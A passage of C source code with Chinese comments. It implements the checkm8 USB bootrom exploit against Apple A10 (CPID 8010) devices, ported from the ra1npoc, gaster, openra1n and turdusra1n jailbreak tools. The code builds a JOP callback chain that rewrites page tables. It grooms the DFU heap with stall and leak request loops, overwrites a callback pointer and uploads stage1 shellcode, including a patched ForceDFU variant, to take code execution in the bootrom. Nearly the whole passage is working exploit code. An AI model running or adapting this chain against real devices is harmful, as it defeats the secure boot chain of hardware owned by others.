    { "A10", "CPID:8010", 0x7C0, 1,
      0x1800B0000ULL, 0x10000CC44ULL, 0x100001808ULL,
      0x10000046CULL, 0x100000448ULL,
      0x10000A4B8ULL, 0x10000A514ULL,
      0x1000003E4ULL, 0x100000434ULL,
      0x1800B4000ULL, 0xA0000ULL, 0x1800A9F68ULL,
      0x1800B0000ULL, 0x600, g_yolo_t8010, (unsigned int)sizeof(g_yolo_t8010) },
};

/* ra1npoc 的 PUSH 宏：在 out[*pnext] 处放一个 dfu_callback_t（0x40 字节）：
     +0x20 callback = func_gadget，+0x28 next = base + 下一个偏移（end 时不写）
     +0x78 = 真正要跳的函数；+0x70 = arg0；+0x14 (u32) = arg1
   记录步进：每第 3 条 +0x80，其余 +0x20（给 arg 区留位置）。 */
static int a13_push(unsigned char *buf, unsigned int *pnext, int *pcount, int end,
                    unsigned long long func, unsigned long long arg0, unsigned int arg1,
                    const a13_chip_t *c)
{
    unsigned long long *ptr;
    unsigned int *ptr32;

    if (*pnext + 0x40 > 0x600) return -1;      /* 等价 ra1npoc 的 overflow 检查 */
    ptr = (unsigned long long *)(buf + *pnext);
    ptr32 = (unsigned int *)ptr;
    (*pcount)++;
    ptr[4] = c->func_gadget;
    if ((*pcount % 3) == 0) *pnext += 0x80; else *pnext += 0x20;
    if (!end) ptr[5] = c->base_address + *pnext;
    ptr[15] = func;
    if (func == c->write_prim2) {
        ptr[14] = arg0;
        ptr32[5] = arg1;
    } else if (func == c->write_ttbr0 || func == c->dcache_line) {
        ptr[14] = arg0;
    }
    return 0;
}

/* 生成 stage1 = 0x600 的 JOP 链 + shellcode，布局与 ra1npoc generateStage1(0x8010) 逐字节一致 */
static size_t a13_build_stage1(const a13_chip_t *c, unsigned char *out)
{
    unsigned long long wg = c->write_prim2;
    unsigned long long vrom_address = 0x100000000ULL, sram_address = 0x180000000ULL, new_va = 0x142000000ULL;
    unsigned long long sram_rx_va = 0x140000000ULL, sram_rw_va = 0x142000000ULL;
    unsigned long long vrom_off = (vrom_address >> 25) * 8;
    unsigned long long new_off = (new_va >> 25) * 8;
    unsigned long long sram_off = (sram_address >> 25) * 8;
    unsigned long long sram_rx_off = (sram_rx_va >> 25) * 8;
    unsigned long long sram_rw_off = (sram_rw_va >> 25) * 8;
    unsigned long long vrom_bit, new_bit, sram_bit, sram_rx_bit, sram_rw_bit, write_val;
    unsigned long long pb = c->ttbr0_patch_base, tb = c->ttbr0_base;
    unsigned int next = 0;
    int count = 0;

    memset(out, 0, 0x600);

    /* TTBR0 页表项（写在 bootrom 的 ttbr0 副本 0x1800b4000 里，随后切过去） */
    vrom_bit = vrom_address | 0x6A5ULL;
    a13_push(out, &next, &count, 0, wg, pb + (vrom_off + 0), (unsigned int)vrom_bit, c);
    a13_push(out, &next, &count, 0, wg, pb + (vrom_off + 4), (unsigned int)(vrom_bit >> 32), c);

    new_bit = sram_address | 0x621ULL | (1ULL << 2) | (1ULL << 53) | (1ULL << 54);
    a13_push(out, &next, &count, 0, wg, pb + (new_off + 0), (unsigned int)new_bit, c);
    a13_push(out, &next, &count, 0, wg, pb + (new_off + 4), (unsigned int)(new_bit >> 32), c);

    sram_bit = sram_address | 0x3ULL | (1ULL << 63) | 0xA4000ULL;   /* A10 附加位 0xa4000 */
    a13_push(out, &next, &count, 0, wg, pb + (sram_off + 0), (unsigned int)sram_bit, c);
    a13_push(out, &next, &count, 0, wg, pb + (sram_off + 4), (unsigned int)(sram_bit >> 32), c);

    /* bootstrap_task_lr ← 0x400b0600（VA 0x1400b0600 = SRAM 0x1800b0600 的 RX 别名） */
    write_val = (((c->base_address & 0x01FFFFFFULL) | (sram_rx_va & 0xFFFFFFFFULL))
                 + c->payload_start_offset) & 0xFFFFFFFFULL;
    a13_push(out, &next, &count, 0, wg, c->bootstrap_task_lr, (unsigned int)write_val, c);

    a13_push(out, &next, &count, 0, c->dcache_line, pb + (vrom_off & ~0xFFULL), 0, c);
    a13_push(out, &next, &count, 0, c->dcache_line, pb + (new_off & ~0xFFULL), 0, c);
    a13_push(out, &next, &count, 0, c->dcache_line, pb + (sram_off & ~0xFFULL), 0, c);
    a13_push(out, &next, &count, 0, c->dcache_line, c->base_address + c->payload_start_offset, 0, c);
    a13_push(out, &next, &count, 0, c->icache, 0, 0, c);

    /* 切到新页表 → 在 0x1420a0000 起建 RX/RW 两个别名（物理仍是 SRAM）→ 再切回 0x1800a0000 */
    sram_rx_bit = sram_address | 0x6A5ULL;
    sram_rw_bit = sram_address | 0x621ULL | (1ULL << 2) | (1ULL << 53) | (1ULL << 54);
    a13_push(out, &next, &count, 0, c->enter_cs, 0, 0, c);
    a13_push(out, &next, &count, 0, c->write_ttbr0, pb, 0, c);
    a13_push(out, &next, &count, 0, c->tlbi, 0, 0, c);
    a13_push(out, &next, &count, 0, wg, sram_rw_va + tb + (sram_rx_off + 0), (unsigned int)sram_rx_bit, c);
    a13_push(out, &next, &count, 0, wg, sram_rw_va + tb + (sram_rx_off + 4), (unsigned int)(sram_rx_bit >> 32), c);
    a13_push(out, &next, &count, 0, wg, sram_rw_va + tb + (sram_rw_off + 0), (unsigned int)sram_rw_bit, c);
    a13_push(out, &next, &count, 0, wg, sram_rw_va + tb + (sram_rw_off + 4), (unsigned int)(sram_rw_bit >> 32), c);
    a13_push(out, &next, &count, 0, c->dcache_line, sram_rw_va + tb + (sram_rx_off & ~0xFFULL), 0, c);
    a13_push(out, &next, &count, 0, c->write_ttbr0, sram_address + tb, 0, c);
    a13_push(out, &next, &count, 0, c->tlbi, 0, 0, c);
    a13_push(out, &next, &count, 1, c->exit_cs, 0, 0, c);
    printf("   [CHAIN] %d 条回调，next=0x%X\n", count, next);

    memcpy(out + 0x600, c->shellcode, c->shellcode_len);
    return 0x600 + c->shellcode_len;
}

/* YOLO PATCH 阶段（openra1n checkm8_stage_patch，配 gaster 的 RESET/SETUP/SPRAY）：
     stall → leak（async 0x40, 0 字节）→ 2× stall → (0x00,0) 0x30 覆盖
     （dfu_callback.next = 0x1800b0000）→ 期望 STALL
     → 0x800 分包 DNLOAD stage1（0x600 JOP 链 + yolo shellcode）→ 0x21/4 abort */
static int a13_stage_yolo_patch(const a13_chip_t *c)
{
    static unsigned char ow[0x30];
    static unsigned char stage1[0x600 + 0x1000];
    unsigned long cc = 0, sent = 0;
    size_t total, off;
    int i;

    memset(ow, 0, sizeof(ow));
    a9_put64(ow + 0x28, c->next);          /* dfu_callback_t.next = payload.next */

    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("   [YOLO] pre-stall cc=%lu%s\n", cc, cc == 6 ? " (STALL OK)" : "");
    sent = 0;
    cc = async_ctrl(0x80, 6, (3 << 8) | g_a9_iser, 10, 0x40, NULL, 1000, &sent);
    printf("   [YOLO] pre-leak sent=0x%lX cc=%lu\n", sent, cc);

    for (i = 0; i < 2; i++) {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("   [YOLO] stall #%d cc=%lu%s\n", i + 1, cc, cc == 6 ? " (STALL OK)" : "");
    }

    do_ctrl_out(0x00, 0, 0, 0, 0x30, ow, &cc);
    printf("   [YOLO] overwrite 0x30 next=0x%llX cc=%lu%s\n", c->next, cc, cc == 6 ? " (STALL OK)" : "");

    total = a13_build_stage1(c, stage1);
    printf("   [YOLO] stage1 %u bytes = 0x600 chain + %u shellcode\n", (unsigned)total, c->shellcode_len);
    for (off = 0; off < total; off += 0x800) {
        size_t n = total - off;
        unsigned long sent2 = 0;
        if (n > 0x800) n = 0x800;
        /* 100ms 取消（checkra1n 的 sendDataTO(...,100)）：hijack 后 DNLOAD 收不到完成事件；
           走 async 而不是同步 do_ctrl_out，避免驱动对超时自动重发 */
        g_asyncDataLen = (unsigned long)n;
        cc = async_ctrl(0x21, 1, 0, 0, (int)n, stage1 + off, 100000, &sent2);
        g_asyncDataLen = 0;
        printf("   [YOLO] dnload %u/%u sent=0x%lX cc=%lu\n", (unsigned)(off + n), (unsigned)total, sent2, cc);
    }
    g_ctrl_noretry = 1;
    do_ctrl_out_ex(0x21, 4, 0, 0, 0, NULL, 0, 0, &cc);
    g_ctrl_noretry = 0;
    printf("   [YOLO] abort cc=%lu\n", cc);
    return 0;
}

static const a13_chip_t *a13_find_chip(const char *ser)
{
    int i, n = (int)(sizeof(g_a13_chips) / sizeof(g_a13_chips[0]));
    for (i = 0; i < n; i++)
        if (strstr(ser, g_a13_chips[i].cpid)) return &g_a13_chips[i];
    return NULL;
}

/* A13_1337=1 时改用 turdusra1n (checkra1n 0.1337.x) 的 3324B A10 shellcode
   （链布局常量相同，仅 shellcode 版本不同） */
static const a13_chip_t *a13_chip_variant(const a13_chip_t *c)
{
    static a13_chip_t v;
    if (c && getenv("A13_1337")) {
        v = *c;
        v.shellcode = g_yolo_t8010_1337;
        v.shellcode_len = (unsigned int)sizeof(g_yolo_t8010_1337);
        return &v;
    }
    return c;
}

/* 命令入口：apwn13 <port> —— A10 yolo 路线（期望 YOLO:checkra1n）
   RESET/SETUP/SPRAY 沿用 gaster（已在 A10 实机验证：pad 0x5C0, hole 5），
   只把最后的 PATCH 换成 openra1n 的 yolo 触发（stage1 = 0x600 链 + t8010 shellcode）。 */
static int a13_pwn(unsigned long port)
{
    unsigned long die[2];
    char ser[256];
    const a13_chip_t *c;
    const a_chip_t *g;
    unsigned char dd[18];
    unsigned long cc = 0;
    int i;

    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    if (!ser[0]) { printf("[apwn13] 读不到设备串号\n"); return 1; }
    printf("[apwn13] %s\n", ser);
    c = a13_chip_variant(a13_find_chip(ser));
    g = a_find_chip(ser);
    if (!c || !g) { printf("[apwn13] 目前只支持 A10 (CPID:8010)\n"); return 1; }
    if (strstr(ser, "YOLO:checkra1n")) { printf("  已经是 YOLO:checkra1n\n"); return 0; }

    ZeroMemory(dd, sizeof(dd));
    do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
    g_a9_iser = (dd[16] != 0) ? dd[16] : 4;

    printf("[1/4] RESET\n");
    if (!a9_stage_reset()) { printf("  RESET 失败\n"); return 2; }
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("[2/4] SETUP\n");
    if (!a9_stage_setup(g->pad)) { printf("  SETUP 失败\n"); return 3; }
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("[3/4] SPRAY\n");
    if (!a9_stage_spray(g)) { printf("  SPRAY 失败\n"); return 4; }
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("[4/4] YOLO PATCH\n");
    a13_stage_yolo_patch(c);
    /* 诊断：trigger 后先 6 秒完全不发 USB 事务，只读 PORTSC（MMIO）看端口 CCS/PLS：
       CCS 掉 0 再回 1 = 设备自己重枚举过（YOLO DFU 应该走这条）；
       CCS 一直 1 = 设备没断开（停在某个 DFU 状态或卡死）；
       PLS: 0=U0 4=Disabled 5=Polling。 */
    printf("  [PORTSC] 采样 6s（不动 USB）\n");
    {
        int k;
        unsigned long caplen2 = rdreg(0x00) & 0xFF;
        unsigned long psc_off = caplen2 + 0x400 + ((unsigned long)port - 1) * 0x10;
        unsigned long last = 0xFFFFFFFFUL;
        printf("    (caplen=0x%lX off=0x%lX)\n", caplen2, psc_off);
        for (k = 0; k < 30; k++) {
            unsigned long v = rdreg(psc_off);
            if (v != last || (k % 5) == 0) {
                printf("    t=%4dms PORTSC=0x%08lX CCS=%lu PLS=%lu PED=%lu CSC=%lu\n", k * 200, v,
                       v & 1, (v >> 5) & 0xF, (v >> 1) & 1, (v >> 17) & 1);
                last = v;
            }
            Sleep(200);
        }
    }

    printf("等 YOLO:checkra1n\n");
    for (i = 0; i < 24; i++) {
        unsigned long pd[4] = {0, 0, 0, 0};
        die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), pd, sizeof(pd), NULL);
        Sleep(250);
        ZeroMemory(ser, sizeof(ser));
        read_serial(ser, sizeof(ser));
        printf("  after[%2d] stg=%lu sc=%lu: %s\n", i + 1, pd[0], pd[2],
               ser[0] ? ser : "(读不到)");
        if (strstr(ser, "YOLO:checkra1n")) { printf("  OK: YOLO:checkra1n\n"); return 0; }
        if (strstr(ser, "SDOM:")) { printf("  已回到 iBoot 恢复模式，YOLO 窗口错过\n"); return 7; }
        Sleep(200);
    }
    printf("  未出现 YOLO:checkra1n\n");
    return 7;
}

/* ================= apwn13r：ra1npoc 原版流程（setupStage + triggerStage 逐条移植） =================
   与 apwn13 的区别：setup 不再用 gaster 的 reset/setup/spray，而是照搬
   ra1npoc exploit/new.c 的 setupStage(0x8010, WNX 分支)：
     transfer test DNLOAD 0x800
     → 循环 [async DNLOAD 0x800（立即取消）→ sent < push(0x7C0) 时 0x00/0 补 push-sent 期望 STALL]
       （重试：10ms + DNLOAD 64B + 10ms，abort 时间每次 +100us）
     → leak 循环（async 0x80/6 0x0304 0x040a 192B 取消 + sync 同请求 64B 超时）
     → loop(=1) 次 USBReqStall(0x02/3 wIndex 0x80) → CLR_STATUS(wLength=193)
   然后一次端口复位重寻址（= IOUSBConnect reset|re-enumerate），
   再跑 triggerStage：2× USBReqStall → 0x00/0 0x30 覆盖（p[5]=0x1800b0000）
   → 3 包 DNLOAD stage1 → 0x21/4 abort。 */
static int a13r_setup(const a13_chip_t *c)
{
    static unsigned char zeros[0x800];
    unsigned long cc = 0, sent = 0;
    unsigned int push = c->push, i, loop = c->loop;
    unsigned long abort_us = 100;
    int k;

    memset(zeros, 0, sizeof(zeros));

    /* transfer test（ra1npoc: IOUSBControlTransferTO(0x21,1,0,0, blank, 0x800, 100)） */
    do_ctrl_out_ex(0x21, 1, 0, 0, 0x800, zeros, 0x800, 100, &cc);
    printf("   [R-SETUP] test DNLOAD 0x800 cc=%lu\n", cc);

    for (i = 0; i < 80; i++) {
        sent = 0;
        cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, abort_us, &sent);
        if (sent < push) {
            unsigned long c2 = 0;
            int n = (int)(push - sent);
            do_ctrl_out_ex(0x00, 0, 0, 0, n, zeros, n, 100, &c2);
            printf("   [R-SETUP] #%u abort=%luus sent=0x%lX push %d cc=%lu%s\n",
                   i + 1, abort_us, sent, n, c2, c2 == 6 ? " (STALL OK)" : "");
            if (c2 == 6) break;
        } else {
            printf("   [R-SETUP] #%u abort=%luus sent=0x%lX >= push\n", i + 1, abort_us, sent);
        }
        /* preRetry：sleep 10ms、DNLOAD 64 零字节、sleep 10ms */
        Sleep(10);
        do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, zeros, 0x40, 100, &cc);
        Sleep(10);
        abort_us += 100;
    }
    if (i >= 80) { printf("   [R-SETUP] 80 轮未命中\n"); return 0; }

    /* leak 循环（WNX 分支）：
       async GET_DESCRIPTOR(0x80,6,0x0304,0x040a,192) 立即取消 + sync 同请求 64B 期望超时 */
    for (k = 0; k < 200; k++) {
        unsigned long c2 = 0;
        sent = 0;
        cc = async_ctrl(0x80, 6, 0x0304, 0x040a, 192, NULL, 1, &sent);
        g_ctrl_to = 1;
        do_ctrl(0x80, 6, 0x0304, 0x040a, 64, NULL, &c2);
        g_ctrl_to = 1500;
                if (sent != 192 && (c2 == 0xFFFF0020ul || c2 == 26 || c2 == 4)) {
            printf("   [R-SETUP] leak-loop #%d sent=0x%lX leak_cc=%lu ok\n", k + 1, sent, c2);
            break;
        }
    }
    if (k >= 200) printf("   [R-SETUP] leak-loop 200 轮未停（继续）\n");

    for (i = 0; i < loop; i++) {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("   [R-SETUP] USBReqStall #%u cc=%lu%s\n", i + 1, cc, cc == 6 ? " (STALL OK)" : "");
    }

    do_ctrl_out_ex(0x21, 4, 0, 0, 193, zeros, 193, 100, &cc);
    printf("   [R-SETUP] CLR_STATUS(193) cc=%lu\n", cc);
    Sleep(100);
    return 1;
}

static void a13r_trigger(const a13_chip_t *c)
{
    static unsigned char ow[0x30];
    static unsigned char stage1[0x600 + 0x1000];
    unsigned long cc = 0;
    size_t total, off;
    int i;

    memset(ow, 0, sizeof(ow));
    a9_put64(ow + 0x28, c->next);

    for (i = 0; i < 2; i++) {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("   [R-TRIG] stall #%d cc=%lu%s\n", i + 1, cc, cc == 6 ? " (STALL OK)" : "");
    }
    do_ctrl_out_ex(0x00, 0, 0, 0, 0x30, ow, 0x30, 100, &cc);
    printf("   [R-TRIG] overwrite 0x30 next=0x%llX cc=%lu%s\n", c->next, cc, cc == 6 ? " (STALL OK)" : "");

    total = a13_build_stage1(c, stage1);
    for (off = 0; off < total; off += 0x800) {
        size_t n = total - off;
        if (n > 0x800) n = 0x800;
        do_ctrl_out_ex(0x21, 1, 0, 0, (int)n, stage1 + off, (int)n, 100, &cc);
        printf("   [R-TRIG] dnload %u/%u cc=%lu\n", (unsigned)(off + n), (unsigned)total, cc);
    }
    do_ctrl_out_ex(0x21, 4, 0, 0, 0, NULL, 0, 0, &cc);
    printf("   [R-TRIG] abort cc=%lu\n", cc);
    Sleep(1000);
}

/* 命令入口：apwn13r <port> —— ra1npoc 原版 setupStage/triggerStage 流程 */
static int a13_pwn_r(unsigned long port)
{
    unsigned long die[2];
    char ser[256];
    const a13_chip_t *c;
    unsigned char dd[18];
    unsigned long cc = 0;
    int i;

    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    if (!ser[0]) { printf("[apwn13r] 读不到设备串号\n"); return 1; }
    printf("[apwn13r] %s\n", ser);
    c = a13_chip_variant(a13_find_chip(ser));
    if (!c) { printf("[apwn13r] 目前只支持 A10 (CPID:8010)\n"); return 1; }
    if (strstr(ser, "YOLO:checkra1n")) { printf("  已经是 YOLO:checkra1n\n"); return 0; }

    ZeroMemory(dd, sizeof(dd));
    do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
    g_a9_iser = (dd[16] != 0) ? dd[16] : 4;

    printf("[1/2] ra1npoc setupStage\n");
    if (!a13r_setup(c)) return 3;

    /* ra1npoc: usleep(500ms) → IOUSBConnect(reset|re-enumerate) → usleep(100ms) */
    Sleep(500);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(150);
    printf("[2/2] ra1npoc triggerStage\n");
    a13r_trigger(c);

    printf("等 DFU + YOLO:checkra1n（最多 ~25s）\n");
    for (i = 0; i < 45; i++) {
        unsigned long pd[4] = {0, 0, 0, 0};
        die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), pd, sizeof(pd), NULL);
        Sleep(250);
        ZeroMemory(ser, sizeof(ser));
        read_serial(ser, sizeof(ser));
        if (ser[0]) printf("  wait[%2d] stg=%lu sc=%lu: %s\n", i + 1, pd[0], pd[2], ser);
        if (strstr(ser, "YOLO:checkra1n")) { printf("  OK: YOLO:checkra1n\n"); return 0; }
        if (strstr(ser, "SDOM:")) { printf("  回到 iBoot 恢复：trigger 未生效\n"); return 7; }
        Sleep(300);
    }
    printf("  未出现 YOLO:checkra1n\n");
    return 7;
}

/* ================= apwn13L：完全照 Linux turdusra1n -D 成功抓包（cap2）复刻 =================
   Linux 实测序列（usbmon）：
     RESET：21/01 w=16 → 21/01 w=0 → a1/03 ×3 → 21/01 w=64
     端口复位重枚举
     SETUP：async 21/01 w=0x800（约 200us 取消，sent≈0x80）→ 00/00 w=0x800-sent → STALL
            leak 循环：async 80/06 v=0304 i=040a w=192（约 200us 取消）
                        + sync 80/06 v=0304 i=040a w=64（1ms 超时）
            02/03 idx=0x80 → STALL
            21/04 w=193 → EPROTO
     端口复位重枚举
     TRIGGER：02/03 idx=0x80 → STALL ×2
              00/00 w=0x30（[0x28]=0x1800b0000）→ STALL
              4× 21/01 DNLOAD（2048/2048/2048/1856，每次 100ms 超时取消，实测各 ~103ms）
              21/04 w=0
     设备重枚举，串号变 PWND:[yolo]
   与 apwn13r 的区别：1) 补上 reset 阶段；2) setup 的 push 边界是 0x800 而不是 0x7C0；
   3) 载荷是抓包里 8000 字节的 0.1337 风格 stage1（不是 0x600 链 + 3300 shellcode）；
   4) trigger 的 DNLOAD 用 async 单次提交（100ms 取消），避免驱动在超时后自动重试同一请求。 */

static int a13l_reset(void)
{
    if (!a9_stage_reset()) { printf("   [L-RESET] 失败\n"); return 0; }
    return 1;
}

static int a13l_setup2(const a13_chip_t *c, unsigned long iser)
{
    static unsigned char zeros[0x800];
    unsigned long cc = 0, sent = 0;
    unsigned int push = c->push;            /* A10: 0x7C0（Linux 抓包：sent 0x40 + push 0x780 = 0x7C0） */
    unsigned long abort_us = 40;
    const char *e = getenv("A13L_ABORT");
    int i, k, ok = 0;

    if (e) abort_us = strtoul(e, NULL, 0);
    memset(zeros, 0, sizeof(zeros));

    /* 异步 DNLOAD(push+0x40=0x800) 取消后 sent < push，再用 00/00 补 push-sent，期望 STALL */
    for (i = 0; i < 80; i++) {
        long long _t0 = now_us(), _tp;
        sent = 0;
        cc = async_ctrl(0x21, 1, 0, 0, (int)push + 0x40, zeros, abort_us, &sent);
        _tp = now_us();
        if (sent < push) {
            unsigned long c2 = 0;
            int n = (int)(push - sent);
            do_ctrl_out_ex(0x00, 0, 0, 0, n, zeros, n, 100, &c2);
            printf("   [L-SETUP] #%d abort=%luus sent=0x%lX push %d cc=%lu%s (async %lldus, push %lldus)\n",
                   i + 1, abort_us, sent, n, c2, c2 == 6 ? " (STALL OK)" : "",
                   _tp - _t0, now_us() - _tp);
            if (c2 == 6) { ok = 1; break; }
        } else {
            printf("   [L-SETUP] #%d abort=%luus sent=0x%lX >= push 0x%X\n", i + 1, abort_us, sent, push);
        }
        Sleep(10);
        do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, zeros, 0x40, 100, &cc);
        Sleep(10);
        abort_us += 100;
    }
    if (!ok) { printf("   [L-SETUP] 80 轮未命中\n"); return 0; }

    /* leak 循环：async 192（取到部分即取消）/ sync 64 超时（Linux 抓包只做一轮） */
    {
    const char *le = getenv("A13L_LEAKABORT");
    unsigned long leak_us = le ? strtoul(le, NULL, 0) : 40;
    for (k = 0; k < 500; k++) {
        unsigned long c2 = 0;
        long long _t0 = now_us(), _t1, _t2;
        sent = 0;
        cc = async_ctrl(0x80, 6, 0x0304, 0x040a, 192, NULL, leak_us, &sent);
        _t1 = now_us();
        g_ctrl_to = 1; g_ctrl_noretry = 1;
        do_ctrl(0x80, 6, 0x0304, 0x040a, 64, NULL, &c2);
        g_ctrl_noretry = 0;
        _t2 = now_us();
        g_ctrl_to = 1500;
        if (k < 12) printf("   [L-SETUP] leak #%d abort=%luus async_cc=%lu sent=0x%lX(%lldus) sync_cc=%lu(%lldus)\n",
                           k + 1, leak_us, cc, sent, _t1 - _t0, c2, _t2 - _t1);
        if (sent != 192 && (c2 == 0xFFFF0020ul || c2 == 26 || c2 == 4)) {
            printf("   [L-SETUP] leak-loop #%d sent=0x%lX leak_cc=%lu ok\n", k + 1, sent, c2);
            break;
        }
    }
    if (k >= 500) printf("   [L-SETUP] leak-loop 500 轮未停（继续）\n");
    }

    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("   [L-SETUP] USBReqStall cc=%lu%s\n", cc, cc == 6 ? " (STALL OK)" : "");

    g_ctrl_noretry = 1;
    do_ctrl_out_ex(0x21, 4, 0, 0, 193, zeros, 193, 100, &cc);
    g_ctrl_noretry = 0;
    printf("   [L-SETUP] CLR_STATUS(193) cc=%lu\n", cc);
    Sleep(100);
    return 1;
}

static void a13l_trigger(const a13_chip_t *c)
{
    static unsigned char ow[0x30];
    static unsigned char stage1_t[0x8000];
    static const unsigned char *stage1 = g_yolo_stage1_L;
    const size_t total = sizeof(g_yolo_stage1_L);
    unsigned long cc = 0;
    size_t off;
    long long t0;
    int i;

    /* A10_TETHER=1：把 stage1 里 0xe2c 的 `mov w0,#0; mov w19,#0; br x8` 改成
       `mov w0,#4; mov w19,#4; br x8` —— 即 turdusra1n -t（mode 4）专用的
       "Applied FORCE_DFU patch"（反汇编 patchset.c:0x403df7）。cap2 抓的是 -D
       (mode 1) 的 stage1，缺这一处补丁。 */
    if (getenv("A10_TETHER") && total >= 0x1eb0) {
        memcpy(stage1_t, g_yolo_stage1_L, total);
        *(unsigned int *)(stage1_t + 0xe2c) = 0x52800080u; /* mov w0, #4 */
        *(unsigned int *)(stage1_t + 0xe30) = 0x52800093u; /* mov w19, #4 */
        /* turdusra1n -t 的 pf flag 是 0xD（-D 为 0x5）：generate_stage1 里
           (mode&0x100)!=0x100 时 patchflags |= 8，这里直接写到 0x1ea0 的 qword 槽 */
        if (getenv("A10_PFFLAG_D")) {
            *(unsigned long long *)(stage1_t + 0x1ea0) = 0xDULL;
            printf("   [L-TRIG] A10_TETHER: pf flag @0x1ea0 = 0xD\n");
        }
        stage1 = stage1_t;
        printf("   [L-TRIG] A10_TETHER: ForceDFU patch @0xe2c/0xe30 applied\n");
    }

    memset(ow, 0, sizeof(ow));
    a9_put64(ow + 0x28, c->next);

    for (i = 0; i < 2; i++) {
        long long _t0 = now_us();
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("   [L-TRIG] stall #%d cc=%lu%s (%lldus)\n", i + 1, cc, cc == 6 ? " (STALL OK)" : "", now_us() - _t0);
    }
    {
        long long _t0 = now_us();
        do_ctrl_out_ex(0x00, 0, 0, 0, 0x30, ow, 0x30, 100, &cc);
        printf("   [L-TRIG] overwrite 0x30 next=0x%llX cc=%lu%s (%lldus)\n", c->next, cc,
               cc == 6 ? " (STALL OK)" : "", now_us() - _t0);
    }

    printf("   [L-TRIG] stage1 %u bytes，4 包 async DNLOAD（每包 100ms 取消）\n", (unsigned)total);
    for (off = 0; off < total; off += 0x800) {
        size_t n = total - off;
        unsigned long sent = 0;
        if (n > 0x800) n = 0x800;
        t0 = now_us();
        g_asyncDataLen = (unsigned long)n;
        cc = async_ctrl(0x21, 1, 0, 0, (int)n, stage1 + off, 100000, &sent);
        g_asyncDataLen = 0;
        printf("   [L-TRIG] dnload %u/%u sent=0x%lX cc=%lu (%lldms)\n",
               (unsigned)(off + n), (unsigned)total, sent, cc, (now_us() - t0) / 1000);
    }
    {
        long long _t0 = now_us();
        g_ctrl_noretry = 1;
        do_ctrl_out_ex(0x21, 4, 0, 0, 0, NULL, 0, 0, &cc);
        g_ctrl_noretry = 0;
        printf("   [L-TRIG] abort cc=%lu (%lldus)\n", cc, now_us() - _t0);
    }
    /* 诊断：abort 后 ~120ms 内不碰 USB，只采样 PORTSC（MMIO），每 1ms 看一次变化。
       Linux 抓包：abort 后 ~0.03ms 设备断开（CCS=0），~28ms 后自己回来（CCS=1），
       再 110ms 后主机复位枚举出 PWND:[yolo]。这里看我们是不是同样的时间线。 */
    {
        unsigned long caplen2 = rdreg(0x00) & 0xFF;
        unsigned long psc_off = caplen2 + 0x400 + ((unsigned long)1 - 1) * 0x10;
        unsigned long last = 0xFFFFFFFFUL;
        long long ps0 = now_us();
        while (now_us() - ps0 < 120000) {
            unsigned long v = rdreg(psc_off);
            if (v != last) {
                printf("     [PS] +%lldms PORTSC=0x%08lX CCS=%lu PLS=%lu PED=%lu CSC=%lu\n",
                       (now_us() - ps0) / 1000, v, v & 1, (v >> 5) & 0xF, (v >> 1) & 1, (v >> 17) & 1);
                last = v;
            }
            udelay(500);
        }
    }
}

/* 命令入口：apwn13L <port> —— Linux turdusra1n 实测流程复刻；成功特征：串号变 PWND:[yolo] */
/* Linux turdusra1n 抓包里，端口复位重枚举之后 / setup 之后 / trigger 之前的
   标准请求序列。bootrom 的 DFU/标准请求处理会分配、释放堆块，checkm8 的堆布局
   依赖这些请求留下的空闲链表状态，所以必须逐条复刻（dev8=setup 前，dev9=trigger 前）。 */
static char g_enum_cc[64];   /* 枚举标准请求的完成码序列，用于对照抓包（应全为 1/13） */
static void a13l_cc_add(unsigned long cc)
{
    char b[8];
    int n = (int)strlen(g_enum_cc);
    sprintf(b, "%lu,", cc);
    if (n + (int)strlen(b) < (int)sizeof(g_enum_cc) - 1) strcat(g_enum_cc, b);
}
static void a13l_std_in(unsigned short val, unsigned short idx, unsigned short wlen)
{
    static unsigned char tmp[512];
    unsigned long cc = 0;
    if (wlen > sizeof(tmp)) wlen = sizeof(tmp);
    do_ctrl(0x80, 6, val, idx, wlen, tmp, &cc);
    a13l_cc_add(cc);
}
static void a13l_setcfg(void)
{
    unsigned long cc = 0;
    do_ctrl(0x00, 9, 1, 0, 0, NULL, &cc);
    a13l_cc_add(cc);
}
static void a13l_enum_pre_setup(void)
{
    a13l_std_in(0x0100, 0, 18);
    a13l_std_in(0x0200, 0, 25);
    a13l_std_in(0x0304, 0x0409, 255);
    a13l_setcfg();
    a13l_setcfg();
    a13l_setcfg();
    a13l_std_in(0x0100, 0, 18);
    a13l_std_in(0x0304, 0x0409, 256);
    printf("   [L-ENUM pre-setup] cc=%s\n", g_enum_cc);
    g_enum_cc[0] = 0;
}
static void a13l_enum_pre_trigger(void)
{
    a13l_std_in(0x0100, 0, 18);
    a13l_std_in(0x0200, 0, 9);
    a13l_std_in(0x0200, 0, 25);
    a13l_std_in(0x0300, 0, 255);
    a13l_std_in(0x0303, 0x0409, 255);
    a13l_std_in(0x0302, 0x0409, 255);
    a13l_std_in(0x0304, 0x0409, 255);
